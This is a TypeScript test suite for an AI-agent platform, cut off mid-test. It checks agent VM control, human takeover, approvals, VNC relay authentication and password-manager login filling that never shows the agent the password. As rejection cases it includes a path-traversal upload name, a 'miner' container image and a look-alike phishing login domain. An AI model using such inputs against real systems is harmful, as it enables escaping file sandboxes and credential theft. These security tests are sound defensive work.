import { pointOf } from "../src/computers.ts";
import { issueToken, resolveToken, revokeToken, sha } from "../src/auth.ts";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import fs from "node:fs/promises";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import WebSocket, { WebSocketServer } from "ws";
import type { ComputerSpec, DeviceCapabilities, KeyCombo, LoginFillResult, Message } from "@bubble-ai/core";
import { LoginError } from "../src/logins.ts";
import { vncAuthResponse } from "../src/vnc-relay.ts";
import type { HarnessAdapter, RunInput } from "@bubble-ai/adapters";
import { WispClient } from "@bubble-ai/sdk";
import { ComputerHost } from "../../node/src/computers/index.ts";
import type { Driver, Shot } from "../../node/src/computers/driver.ts";
import { localFiles } from "../../node/src/computers/transfer.ts";
import { mkdirSync } from "node:fs";
import { NodeDaemon } from "../../node/src/daemon.ts";
import { hashCode } from "../../node/src/screen-lock.ts";
import { buildHub } from "../src/app.ts";
import { makeRoomFor } from "./room.ts";
import type { Hub } from "../src/hub.ts";

// a 1x1 JPEG
const JPEG = Buffer.from("/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wgALCAABAAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA=", "base64");

/** what the fake VM's browser says when asked to fill a login */
let fillAnswer: () => LoginFillResult = () => ({ filled: ["username", "password"], submitted: true });

/** Everything the fake computers were asked to do. */
const did: { computer: string; op: string; args: unknown[] }[] = [];
let rfbPort = 0;

function fakeDriver(spec: ComputerSpec): Driver {
  const log = (op: string, ...args: unknown[]) => void did.push({ computer: spec.id, op, args });
  const vmHome = path.join(dir, "vm-homes", spec.id);
  mkdirSync(vmHome, { recursive: true });
  let clip = "";
  return {
    clipboard: { get: async () => clip, set: async (t) => void (clip = t) },
    files: localFiles(vmHome),
    label: "fake",
    screenSize: async () => ({ width: 2560, height: 1600 }),
    screenshot: async (): Promise<Shot> => (log("screenshot"), { jpeg: JPEG, width: 1280, height: 800 }),
    move: async (x, y) => log("move", x, y),
    click: async (x, y, b, n) => log("click", x, y, b, n),
    mouse: async (x, y, b, down) => log("mouse", x, y, b, down),
    drag: async (x, y, tx, ty) => log("drag", x, y, tx, ty),
    scroll: async (x, y, d, n) => log("scroll", x, y, d, n),
    type: async (t) => log("type", t),
    key: async (c: KeyCombo) => log("key", c),
    open: async (t) => log("open", t),
    run: spec.kind === "vm" ? async (cmd, _t, env) => (env ? log("run", cmd, env) : log("run", cmd), { exitCode: 0, output: `ran ${cmd}${env ? ` with ${Object.values(env).join(" ")}` : ""}` }) : undefined,
    start: spec.kind === "vm" ? async () => log("start") : undefined,
    stop: async () => log("stop"),
    destroy: async () => log("destroy"),
    vnc: spec.kind === "vm" ? async () => net.connect(rfbPort, "127.0.0.1") : undefined,
    fillLogin: spec.kind === "vm" ? async (l) => (log("fill_login", l), fillAnswer()) : undefined,
  };
}

class FakeHost extends ComputerHost {
  private fakes = new Map<string, Driver>();
  async capabilities(): Promise<DeviceCapabilities> {
    return { platform: "linux", arch: "x64", screen: { ok: true, detail: "fake screen" }, vm: { ok: true, detail: "fake docker" } };
  }
  async driver(spec: ComputerSpec): Promise<Driver> {
    let d = this.fakes.get(spec.id);
    if (!d) this.fakes.set(spec.id, (d = fakeDriver(spec)));
    return d;
  }
}

const calls: RunInput[] = [];
/** what the fake harness does during a run, besides answering */
let duringRun: ((input: RunInput) => Promise<string | void>) | null = null;
const fake: HarnessAdapter = {
  id: "custom",
  label: "Fake",
  binary: "true",
  async run(input) {
    calls.push(input);
    const said = duringRun ? await duringRun(input) : undefined;
    return { finalText: said || `ok ${calls.length}`, sessionId: "s" };
  },
};

let dir: string;
let home: string;
let url: string;
let hub: Hub;
let close: () => Promise<void>;
let daemon: NodeDaemon;
let owner: WispClient;
let agentApi: WispClient;
let nodeId: string;
let agentId: string;
let rfb: net.Server;
/** a fake Orgo websockify: wants the password as ?token=, then again as VNC authentication, then echoes */
let websockify: WebSocketServer;
let nodeDir: string;
let member: WispClient;
const orgoCalls: { method: string; url: string; body: any }[] = [];

const waitFor = async <T>(fn: () => Promise<T | undefined> | T | undefined, ms = 5000): Promise<T> => {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    const v = await fn();
    if (v) return v;
    await new Promise((r) => setTimeout(r, 25));
  }
  throw new Error("timed out");
};

const allMessages = async (): Promise<Message[]> => {
  const out: Message[] = [];
  for (const ch of await owner.channels()) out.push(...(await owner.messages(ch.id, { limit: 100 })).messages);
  return out;
};

/** A plain chat room: the API only makes teams of two or more agents. */
const room = async (body: Parameters<typeof makeRoomFor>[2]) => (await makeRoomFor(hub, owner, body)).data;

beforeAll(async () => {
  dir = await fs.mkdtemp(path.join(os.tmpdir(), "wisp-computers-"));
  // a fake VNC server: says hello like RFB, then echoes
  rfb = net.createServer((s) => {
    s.write("RFB 003.008\n");
    s.on("data", (d) => s.write(d));
  });
  await new Promise<void>((r) => rfb.listen(0, "127.0.0.1", r));
  rfbPort = (rfb.address() as net.AddressInfo).port;

  websockify = new WebSocketServer({ port: 0, host: "127.0.0.1" });
  await new Promise<void>((r) => websockify.once("listening", r));
  websockify.on("connection", (s, req) => {
    if (new URL(req.url ?? "/", "http://x").searchParams.get("token") !== "pw/1") return s.close(4401, "bad token");
    const challenge = Buffer.from("0123456789abcdef");
    let step = 0;
    let got = Buffer.alloc(0);
    s.send("RFB 003.008\n");
    s.on("message", (d) => {
      got = Buffer.concat([got, Buffer.from(d as Buffer)]);
      if (step === 0 && got.length >= 12) {
        got = got.subarray(12);
        step = 1;
        s.send(Buffer.from([1, 2])); // one security type: VNC authentication
      }
      if (step === 1 && got.length >= 1) {
        if (got[0] !== 2) return s.close(4400, "not vnc auth");
        got = got.subarray(1);
        step = 2;
        s.send(challenge);
      }
      if (step === 2 && got.length >= 16) {
        const ok = got.subarray(0, 16).equals(vncAuthResponse(challenge, "pw/1"));
        got = got.subarray(16);
        step = 3;
        s.send(Buffer.from([0, 0, 0, ok ? 0 : 1]));
        if (!ok) return s.close(4403, "wrong password");
      }
      if (step === 3 && got.length) {
        s.send(got);
        got = Buffer.alloc(0);
      }
    });
  });

  // existing agents on the "device"
  home = path.join(dir, "home");
  await fs.mkdir(path.join(home, ".hermes", "memories"), { recursive: true });
  await fs.writeFile(path.join(home, ".hermes", "SOUL.md"), "# Mac Helper\n\nWarm and brief.");
  await fs.writeFile(path.join(home, ".hermes", "memories", "MEMORY.md"), "- The user likes short answers.");
  await fs.mkdir(path.join(home, ".claude", "agents"), { recursive: true });
  await fs.writeFile(path.join(home, ".claude", "agents", "reviewer.md"), "---\nname: reviewer\ndescription: Reviews code\nmodel: opus\n---\nYou review pull requests carefully.");

  const built = await buildHub({ dataDir: path.join(dir, "hub"), setupCode: false });
  hub = built.hub;
  hub.orgoWs = `ws://127.0.0.1:${(websockify.address() as net.AddressInfo).port}`;
  hub.fetchImpl = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const u = String(input);
    const body = init?.body ? JSON.parse(String(init.body)) : undefined;
    orgoCalls.push({ method: init?.method ?? "GET", url: u, body });
    const json = (v: unknown, status = 200) => new Response(JSON.stringify(v), { status, headers: { "content-type": "application/json" } });
    const auth = (init?.headers as Record<string, string>)?.authorization;
    if (auth !== "Bearer sk_good") return json({ error: "Invalid API key" }, 401);
    if (u.endsWith("/workspaces") && init?.method === "GET") return json({ workspaces: [] });
    if (u.endsWith("/workspaces")) return json({ id: "ws-orgo" });
    if (u.endsWith("/computers") && init?.method === "POST") return json({ id: "11111111-1111-4111-8111-111111111111", name: body.name, status: "running", instance_id: "inst-1" });
    if (u.includes("/vnc-password")) return json({ password: "pw/1" });
    if (u.includes("/screenshot")) return json({ success: true, image: JPEG.toString("base64"), width: 1280, height: 800 });
    return json({ success: true });
  }) as typeof fetch;
  await built.app.listen({ port: 0, host: "127.0.0.1" });
  url = `http://127.0.0.1:${(built.app.server.address() as { port: number }).port}`;
  close = () => built.app.close();

  const setup = await (await fetch(url + "/api/setup", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "me@example.com", name: "Me", password: "password123", features: "everything" }) })).json();
  owner = new WispClient({ url, token: setup.token });
  await room({ name: "general" });
  const created = await owner.request("POST", "/api/nodes", { name: "box" });
  nodeId = created.node.id;
  const agent = await owner.request("POST", "/api/agents", { handle: "nova", name: "Nova", harness: "custom", nodeId, settings: { respondTo: "anyone" } });
  agentId = agent.id;
  agentApi = new WispClient({ url, token: (await owner.request("POST", `/api/agents/${agentId}/token`)).token });
  nodeDir = path.join(dir, "node");
  daemon = new NodeDaemon({ hub: url, token: created.token, name: "box", dir: nodeDir, discoverHome: home }, () => {}, { custom: fake }, new FakeHost({ dir: nodeDir }));
  daemon.start();
  await waitFor(async () => (await owner.agents()).find((a) => a.status === "online"));
});

afterAll(async () => {
  daemon?.stop();
  await close();
  rfb?.close();
  websockify?.close();
  await fs.rm(dir, { recursive: true, force: true });
});

describe("computers", () => {
  it("knows what each device offers and which agents already live there", async () => {
    const node = await waitFor(async () => (await owner.request<any[]>("GET", "/api/nodes")).find((n) => n.capabilities && n.discovered.length));
    // nobody's own screen is offered
    expect(node.capabilities).toMatchObject({ screen: { ok: false }, vm: { ok: true } });
    expect(node.discovered.map((d: any) => d.key).sort()).toEqual(["claude-code:reviewer", "hermes:default"]);
    // contents stay on the device until someone imports one
    expect(node.discovered[0].soul).toBeUndefined();
  });

  it("gives an agent a VM it can see and use, with coordinates from its screenshots", async () => {
    const vm = await owner.request("POST", "/api/computers", { kind: "vm", nodeId, name: "Nova's desk" });
    await owner.request("POST", "/api/members", { email: "m@example.com", name: "Mem", password: "password123", role: "member" });
    const memberToken = (await (await fetch(url + "/api/auth/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "m@example.com", password: "password123" }) })).json()).token;
    member = new WispClient({ url, token: memberToken });
    // someone else's device takes VMs only once its owner shares it, and never a custom image from a member
    await expect(member.request("POST", "/api/computers", { kind: "vm", nodeId, name: "x" })).rejects.toThrow(/Me's device/);
    await owner.request("PATCH", `/api/nodes/${nodeId}`, { shared: true });
    await expect(member.request("POST", "/api/computers", { kind: "vm", nodeId, name: "x", image: "evil/miner" })).rejects.toThrow(/only owners/);
    await owner.request("PATCH", `/api/nodes/${nodeId}`, { shared: false });
    expect(vm).toMatchObject({ kind: "vm", transport: "vnc", online: true });
    await waitFor(async () => (await owner.request("GET", `/api/computers/${vm.id}`)).status === "ready");
    expect(did.some((d) => d.computer === vm.id && d.op === "start")).toBe(true);

    await owner.request("PATCH", `/api/agents/${agentId}`, { computerId: vm.id });
    const shot = await agentApi.computer({ action: "screenshot" });
    expect(shot).toMatchObject({ mime: "image/jpeg", width: 1280, height: 800 });
    await agentApi.computer({ action: "click", x: 100, y: 50, space: { width: 1280, height: 800 } });
    expect(did.at(-1)).toEqual({ computer: vm.id, op: "click", args: [200, 100, "left", 1] });
    await agentApi.computer({ action: "key", keys: "ctrl+L" });
    expect(did.at(-1)?.args[0]).toEqual({ mods: ["ctrl"], key: "l" });
    expect(await agentApi.computer({ action: "run", command: "ls" })).toEqual({ exitCode: 0, output: "ran ls" });
    // agents can't throw their computer away
    await expect(agentApi.computer({ action: "destroy" })).rejects.toThrow(/only people/);

    // the next run knows about the computer and works in the folder it shares with the VM
    const general = (await owner.channels()).find((c) => c.name === "general")!;
    const before = calls.length;
    await owner.send(general.id, "@nova what do you see?");
    await waitFor(() => calls.length > before);
    expect(calls.at(-1)!.prompt).toContain("## Your computer");
    expect(calls.at(-1)!.prompt).toContain("Nova's desk");
    expect(calls.at(-1)!.cwd).toContain(path.join("computers"));
    expect(calls.at(-1)!.cwd).toMatch(/files$/);
  });

  it("holds agents back while a person has control, and wakes the agent that asked for help", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await agentApi.computerHelp("Sign in to Zendesk so I can work the support queue.");
    const card = await waitFor(async () => (await allMessages()).find((m) => m.parts.some((p) => p.type === "computer" && p.request?.includes("Zendesk"))));
    expect(card.author).toEqual({ kind: "agent", id: agentId });
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).help).toMatchObject({ agentId, request: expect.stringContaining("Zendesk") });

    // people need control before they can type
    await expect(owner.request("POST", `/api/computers/${vm.id}/act`, { action: { action: "type", text: "hi" } })).rejects.toThrow(/take control/);
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: true });
    await expect(agentApi.computer({ action: "click", x: 1, y: 1 })).rejects.toThrow(/Me is using/);
    await owner.request("POST", `/api/computers/${vm.id}/act`, { action: { action: "type", text: "secret" } });
    expect(did.at(-1)).toMatchObject({ op: "type", args: ["secret"] });
    // screenshots still work, so the agent can see what's happening
    await agentApi.computer({ action: "screenshot" });

    const before = calls.length;
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: false, note: "Signed in." });
    await waitFor(() => calls.length > before);
    expect(calls.at(-1)!.prompt).toContain("@nova Signed in.");
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).help).toBeNull();
    await agentApi.computer({ action: "click", x: 1, y: 1 });
  });

  it("drops a help request once the agent is working again without it", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    // someone skips the request and messages the agent instead
    await agentApi.computerHelp("Enter the 2FA code for me.");
    await waitFor(async () => (await owner.request("GET", `/api/computers/${vm.id}`)).help);
    const general = (await owner.channels()).find((c) => c.name === "general")!;
    await owner.send(general.id, "@nova never mind, skip that site");
    await waitFor(async () => (await owner.request("GET", `/api/computers/${vm.id}`)).help === null);

    // or the agent goes ahead on the computer by itself
    await agentApi.computerHelp("Accept the cookie banner?");
    await waitFor(async () => (await owner.request("GET", `/api/computers/${vm.id}`)).help);
    await agentApi.computer({ action: "click", x: 1, y: 1 });
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).help).toBeNull();
  });

  it("lets an agent take its computer back from a person who stopped using it", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: true });
    await expect(agentApi.computer({ action: "click", x: 1, y: 1 })).rejects.toThrow(/is using/);
    // taking it again while you have it only says you're still there
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: true });
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).controller).toMatchObject({ kind: "user" });

    // half a minute isn't long enough; the time in Settings (10 minutes) is, and the agent gets it back
    (hub.computers as any).control.get(vm.id).touched -= 31_000;
    await expect(agentApi.computer({ action: "click", x: 1, y: 1 })).rejects.toThrow(/is using/);
    (hub.computers as any).control.get(vm.id).touched -= 10 * 60_000;
    await agentApi.computer({ action: "click", x: 1, y: 1 });
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).controller).toBeNull();
  });

  it("wakes an agent it refused, in the same chat, once you hand the computer back", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    const dm = await owner.request("POST", `/api/dm/${agentId}`);
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: true });
    let refused = "";
    duringRun = async () => {
      duringRun = null;
      refused = await agentApi.computer({ action: "click", x: 1, y: 1 }).then(() => "", (e) => (e as Error).message);
      return "I'm waiting for the computer.";
    };
    await owner.send(dm.id, "click the button");
    await waitFor(async () => (await owner.messages(dm.id)).messages.find((m) => m.body === "I'm waiting for the computer."));
    expect(refused).toMatch(/You'll hear when it's free/);
    const before = calls.length;
    await owner.request("POST", `/api/computers/${vm.id}/control`, { take: false });
    await waitFor(() => calls.length > before || undefined);
    expect(calls.at(-1)!.prompt).toContain(`Me handed ${vm.name} back. You were refused`);
  });

  it("serves the screen as an image", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    const res = await fetch(`${url}/api/computers/${vm.id}/screen`, { headers: { authorization: `Bearer ${(owner as any).opts.token}` } });
    expect(res.headers.get("content-type")).toBe("image/jpeg");
    expect(Buffer.from(await res.arrayBuffer()).subarray(0, 2)).toEqual(Buffer.from([0xff, 0xd8]));
  });

  it("moves clipboard text and files between a person's device and a VM, without taking control", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await owner.request("PUT", `/api/computers/${vm.id}/clipboard`, { text: "héllo from my laptop" });
    expect(await owner.request("GET", `/api/computers/${vm.id}/clipboard`)).toEqual({ text: "héllo from my laptop" });

    const send = (name: string, body: Buffer, folder = "~/Desktop") =>
      fetch(`${url}/api/computers/${vm.id}/files?folder=${encodeURIComponent(folder)}`, { method: "POST", headers: { authorization: `Bearer ${(owner as any).opts.token}`, "content-type": "application/octet-stream", "x-filename": encodeURIComponent(name) }, body: new Uint8Array(body) });
    const upRes = await send("report.pdf", Buffer.from([0, 1, 2, 255]));
    const up = await upRes.json();
    expect(up).toEqual({ path: expect.any(String) });
    expect(up.path).toMatch(/Desktop[/\\]report\.pdf$/);
    // a name that's taken gets a number, never overwrites
    expect((await (await send("report.pdf", Buffer.from("again"))).json()).path).toMatch(/report \(1\)\.pdf$/);
    expect((await send("../escape.txt", Buffer.from("x"))).status).toBe(400);
    await owner.request("POST", `/api/computers/${vm.id}/files/folder`, { folder: "~", name: "Projects" });

    const home = await owner.request<any>("GET", `/api/computers/${vm.id}/files`);
    expect(home.entries.map((e: any) => [e.name, e.dir])).toEqual([["Desktop", true], ["Projects", true]]);
    expect(home.parent).toBeNull();
    const desktop = await owner.request<any>("GET", `/api/computers/${vm.id}/files?path=${encodeURIComponent("~/Desktop")}`);
    expect(desktop.entries.map((e: any) => e.name)).toEqual(["report (1).pdf", "report.pdf"]);

    const down = await fetch(`${url}/api/computers/${vm.id}/files/download?path=${encodeURIComponent(up.path)}`, { headers: { authorization: `Bearer ${(owner as any).opts.token}` } });
    expect(down.headers.get("content-disposition")).toContain("report.pdf");
    expect(Buffer.from(await down.arrayBuffer())).toEqual(Buffer.from([0, 1, 2, 255]));
    // nothing outside the computer's home folder
    await expect(owner.request("GET", `/api/computers/${vm.id}/files?path=${encodeURIComponent(os.tmpdir())}`)).rejects.toThrow(/home folder/);
    // and it shows in the computer's activity
    expect((await owner.request<any[]>("GET", `/api/computers/${vm.id}/log`)).map((l) => l.text)).toEqual(expect.arrayContaining(["Uploaded report.pdf", "Downloaded report.pdf", "Made the folder Projects"]));
  });

  it("relays a VM's VNC to the browser through the device", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    const view = await owner.request("POST", `/api/computers/${vm.id}/view`);
    expect(view).toMatchObject({ transport: "vnc", direct: false });
    const ws = new WebSocket(url.replace("http", "ws") + view.url);
    const got: Buffer[] = [];
    ws.on("message", (d) => got.push(Buffer.from(d as Buffer)));
    await new Promise((r) => ws.once("open", r));
    // the hub checks what a viewer sends, so it's RFB: the handshake, then a picture request (the fake echoes)
    const hello = Buffer.concat([Buffer.from("RFB 003.008\n"), Buffer.from([1, 1]), Buffer.from([3, 0, 0, 0, 0, 0, 5, 0, 3, 32])]);
    ws.send(hello);
    await waitFor(() => Buffer.concat(got).length >= 12 + hello.length);
    expect(Buffer.concat(got)).toEqual(Buffer.concat([Buffer.from("RFB 003.008\n"), hello]));
    ws.close();
    // the ticket was single-use
    const again = new WebSocket(url.replace("http", "ws") + view.url);
    const code = await new Promise((r) => again.once("close", (c) => r(c)));
    expect(code).toBe(4401);
  });

  it("revokes unused viewer tickets and active VM viewers with their issuing session", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    const identity = resolveToken(hub.store.db, (owner as any).opts.token)!;
    const token = issueToken(hub.store.db, "session", identity.subjectId, identity.workspaceId, "temporary viewer");
    const viewer = new WispClient({ url, token });
    const unopened = await viewer.request("POST", `/api/computers/${vm.id}/view`);
    const opened = await viewer.request("POST", `/api/computers/${vm.id}/view`);
    const socket = new WebSocket(url.replace("http", "ws") + opened.url);
    await new Promise((r) => socket.once("open", r));
    await new Promise((r) => socket.once("message", r));
    const closed = new Promise<number>((r) => socket.once("close", r));
    revokeToken(hub.store.db, token);
    hub.disconnectRevokedSessions(identity.subjectId);
    expect(await closed).toBe(4401);
    const again = new WebSocket(url.replace("http", "ws") + unopened.url);
    expect(await new Promise((r) => again.once("close", r))).toBe(4401);
    // Revocation is also checked at redemption, without depending on a UI callback.
    const other = issueToken(hub.store.db, "session", identity.subjectId, identity.workspaceId);
    const ticket = await hub.computers.ticket(hub.store.computer(vm.id)!, identity.subjectId, undefined, undefined, sha(other));
    revokeToken(hub.store.db, other);
    expect(hub.computers.redeem(ticket, vm.id)).toBeNull();
  });

  it("refuses host screen creation even for its owner", async () => {
    await expect(owner.request("POST", "/api/computers", { kind: "device", nodeId })).rejects.toThrow(/no longer controls/);
    await expect(member.request("POST", "/api/computers", { kind: "device", nodeId })).rejects.toThrow(/no longer controls/);
  });

  it("stops everything when someone pauses the device there", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await fs.writeFile(path.join(nodeDir, "node.json"), JSON.stringify({ shareScreen: true, paused: true }));
    await waitFor(async () => (await owner.request<any[]>("GET", "/api/nodes"))[0].paused);
    await expect(agentApi.computer({ action: "screenshot" })).rejects.toThrow(/paused/);
    const general = (await owner.channels()).find((c) => c.name === "general")!;
    const before = calls.length;
    await owner.send(general.id, "@nova are you there?");
    await waitFor(async () => (await allMessages()).find((m) => m.parts.some((p) => p.type === "status" && p.text.includes("is paused"))));
    expect(calls.length).toBe(before);
    // resuming picks the waiting request up
    await fs.writeFile(path.join(nodeDir, "node.json"), JSON.stringify({ shareScreen: true }));
    await waitFor(() => calls.length > before);
    expect((await owner.request("GET", `/api/computers/${vm.id}`)).paused).toBe(false);
  });

  it("never advertises native screen control after a legacy screen-on setting", async () => {
    await fs.writeFile(path.join(nodeDir, "node.json"), JSON.stringify({ shareScreen: true }));
    await waitFor(async () => !(await owner.request<any[]>("GET", "/api/nodes"))[0].paused);
    const node = (await owner.request<any[]>("GET", "/api/nodes"))[0];
    expect(node.capabilities.screen).toMatchObject({ ok: false });
    // what the device itself said
    expect(hub.store.nodeCapabilities(node.id)!.screen).toMatchObject({ ok: false, off: true });
  });
});

describe("approvals", () => {
  it("posts an Approve / Deny card and wakes the agent with the answer", async () => {
    const a = await agentApi.requestApproval("Send 3 intros to the Acme team", "Drafts:\n1. …");
    expect(a.status).toBe("pending");
    const card = await waitFor(async () => (await allMessages()).find((m) => m.parts.some((p) => p.type === "approval" && p.approvalId === a.id)));
    expect(card.body).toContain("Send 3 intros");
    await expect(agentApi.request("POST", `/api/approvals/${a.id}/decide`, { approve: true })).rejects.toThrow();
    const before = calls.length;
    const decided = await owner.request("POST", `/api/approvals/${a.id}/decide`, { approve: true, note: "Use the short version." });
    expect(decided).toMatchObject({ status: "approved", note: "Use the short version." });
    await waitFor(() => calls.length > before);
    expect(calls.at(-1)!.prompt).toContain('New message from Me:\nApproved: go ahead with "Send 3 intros to the Acme team". Use the short version.');
    // the card shows the answer; it isn't also said in chat as if the person wrote it
    expect((await allMessages()).some((m) => m.author.kind === "user" && m.body.includes("Approved: go ahead"))).toBe(false);
    await expect(owner.request("POST", `/api/approvals/${a.id}/decide`, { approve: false })).rejects.toThrow(/already approved/);
  });

  it("shows only the card: no line about having asked, and the card stays in what the agent sees", async () => {
    const general = (await owner.channels()).find((c) => c.name === "general")!;
    let askedId = "";
    duringRun = async (input) => {
      const harness = new WispClient({ url, token: input.mcp!.env.BUBBLE_TOKEN });
      askedId = (await harness.requestApproval("Book the venue for Friday", "")).id;
      return "Sent you a quick approval request; once you confirm I'll book it.";
    };
    const before = calls.length;
    await owner.send(general.id, "@nova book the venue for Friday");
    await waitFor(() => calls.length > before && askedId);
    await waitFor(async () => !(await owner.agents()).find((a) => a.id === agentId && a.status === "busy"));
    duringRun = null;
    const said = await allMessages();
    expect(said.some((m) => m.parts.some((p) => p.type === "approval" && p.approvalId === askedId))).toBe(true);
    expect(said.some((m) => m.body.includes("Sent you a quick approval request"))).toBe(false);
    const n = calls.length;
    await owner.request("POST", `/api/approvals/${askedId}/decide`, { approve: false, note: "Saturday instead." });
    await waitFor(() => calls.length > n);
    const prompt = calls.at(-1)!.prompt;
    expect(prompt).toContain('New message from Me:\nDon\'t do "Book the venue for Friday". Saturday instead.');
    expect(prompt).toContain("Book the venue for Friday");
    expect(prompt.indexOf("Book the venue for Friday")).toBeLessThan(prompt.indexOf("New message from Me"));
    await waitFor(async () => !(await owner.agents()).find((a) => a.id === agentId && a.status === "busy"));
  });

  it("keeps an approval between the people in the conversation it was asked in", async () => {
    const a = await agentApi.requestApproval("Delete the old drafts", "");
    await owner.request("POST", "/api/members", { email: "pat@example.com", name: "Pat", password: "password123", role: "member" });
    const login = await (await fetch(url + "/api/auth/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "pat@example.com", password: "password123" }) })).json();
    const pat = new WispClient({ url, token: login.token });
    // asked in the agent's DM with the owner: Pat isn't in it
    expect((await owner.request("GET", "/api/approvals?status=pending")).map((x: any) => x.id)).toContain(a.id);
    expect((await pat.request("GET", "/api/approvals?status=pending")).map((x: any) => x.id)).not.toContain(a.id);
    await expect(pat.request("GET", `/api/approvals/${a.id}`)).rejects.toThrow();
    await expect(pat.request("POST", `/api/approvals/${a.id}/decide`, { approve: true })).rejects.toThrow();
    expect((await owner.request("POST", `/api/approvals/${a.id}/decide`, { approve: false })).status).toBe("denied");
  });
});

describe("logins from a password manager", () => {
  const secrets: Record<string, { username: string; password: string }> = { "it-1": { username: "support@shop.test", password: "hunter2" } };
  const fills = () => did.filter((d) => d.op === "fill_login");
  const noSecrets = async () => {
    const all = JSON.stringify(await allMessages()) + JSON.stringify(await owner.request("GET", "/api/logins")) + JSON.stringify(await owner.request("GET", "/api/approvals"));
    expect(all).not.toContain("hunter2");
    expect(all).not.toContain("ops_good");
  };

  beforeAll(async () => {
    hub.logins.open = async (_kind, token) => {
      if (token !== "ops_good") throw new LoginError("1Password didn't accept that token");
      return {
        vaultName: "Agents",
        list: async () => [
          { id: "it-1", title: "Zendesk", site: "zendesk.com", username: "support@shop.test" },
          { id: "it-2", title: "GitHub", site: "github.com", username: "bot" },
        ],
        secret: async (id) => secrets[id],
      };
    };
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await owner.request("PATCH", `/api/agents/${agentId}`, { computerId: vm.id });
  });
  afterAll(async () => {
    await owner.request("DELETE", "/api/logins/source");
    // these wake-ups count toward the channel's runs-per-minute limit; later tests start fresh
    (hub.guard as unknown as { runs: Map<string, number[]> }).runs.clear();
  });

  it("connects with a working token, and only an owner can", async () => {
    await expect(member.request("PUT", "/api/logins/source", { kind: "1password", token: "ops_good" })).rejects.toThrow(/owner only/);
    await expect(owner.request("PUT", "/api/logins/source", { kind: "1password", token: "ops_bad" })).rejects.toThrow(/didn't accept/);
    // nothing is connected yet: agents are told to ask a person instead
    await expect(agentApi.fillLogin("zendesk.com")).rejects.toThrow(/computer_ask_human/);
    expect(await owner.request("PUT", "/api/logins/source", { kind: "1password", token: "ops_good" })).toMatchObject({ label: "1Password", vaultName: "Agents", count: 2 });
    const listed = await owner.request("GET", "/api/logins");
    expect(listed.source).toMatchObject({ kind: "1password", vaultName: "Agents" });
    expect(listed.logins.map((l: any) => l.site)).toEqual(["zendesk.com", "github.com"]);
    await noSecrets();
  });

  it("asks first, fills after a yes, and the agent never sees the password", async () => {
    const asked = await agentApi.fillLogin("https://www.zendesk.com/login");
    expect(asked.status).toBe("asked");
    const card = await waitFor(async () => (await allMessages()).find((m) => m.parts.some((p) => p.type === "approval" && p.approvalId === asked.approvalId)));
    expect(card.body).toBe("Can I use your Zendesk login?");
    expect((await owner.request("GET", `/api/approvals/${asked.approvalId}`)).login).toMatchObject({ site: "zendesk.com", username: "support@shop.test", source: "1password" });
    expect(fills()).toHaveLength(0);
    // only whoever connected the password manager decides
    await expect(member.request("POST", `/api/approvals/${asked.approvalId}/decide`, { approve: true })).rejects.toThrow();
    const before = calls.length;
    await owner.request("POST", `/api/approvals/${asked.approvalId}/decide`, { approve: true, always: true });
    await waitFor(() => fills().length === 1);
    expect(fills()[0].args[0]).toEqual({ site: "zendesk.com", username: "support@shop.test", password: "hunter2" });
    // other runs can wake the agent too: find the one that says it was filled
    await waitFor(() => calls.slice(before).some((c) => c.prompt.includes("Bubble AI filled the Zendesk login (username, password) and pressed sign in")));
    expect(calls.slice(before).some((c) => c.prompt.includes("hunter2"))).toBe(false);
    expect((await owner.request("GET", "/api/logins")).logins[0].always).toEqual([agentId]);
    await noSecrets();
  });

  it("fills right away once it's allowed always, and asks again after that's taken back", async () => {
    expect(await agentApi.fillLogin("zendesk.com")).toMatchObject({ status: "filled", message: expect.stringContaining("Take a screenshot") });
    expect(fills()).toHaveLength(2);
    fillAnswer = () => ({ filled: [], submitted: false, wrongSite: "zendesk-login.evil.test" });
    expect(await agentApi.fillLogin("zendesk.com")).toMatchObject({ status: "not_filled", message: expect.stringContaining("the page open is on zendesk-login.evil.test") });
    fillAnswer = () => ({ filled: ["username", "password"], submitted: true, cleared: true });
    expect((await agentApi.fillLogin("zendesk.com")).message).toMatch(/the page didn't move on, so Bubble AI took the password back out/);
    fillAnswer = () => ({ filled: ["username", "password"], submitted: true });
    // a subdomain anyone can sign up for isn't the saved site
    await expect(agentApi.fillLogin("acme-help.zendesk.com")).rejects.toThrow(/no saved login for acme-help.zendesk.com/);
    await owner.request("DELETE", `/api/logins/it-1/always/${agentId}`);
    expect((await agentApi.fillLogin("zendesk.com")).status).toBe("asked");
  });

  it("says no when there's no login, and agents can't fill one themselves", async () => {
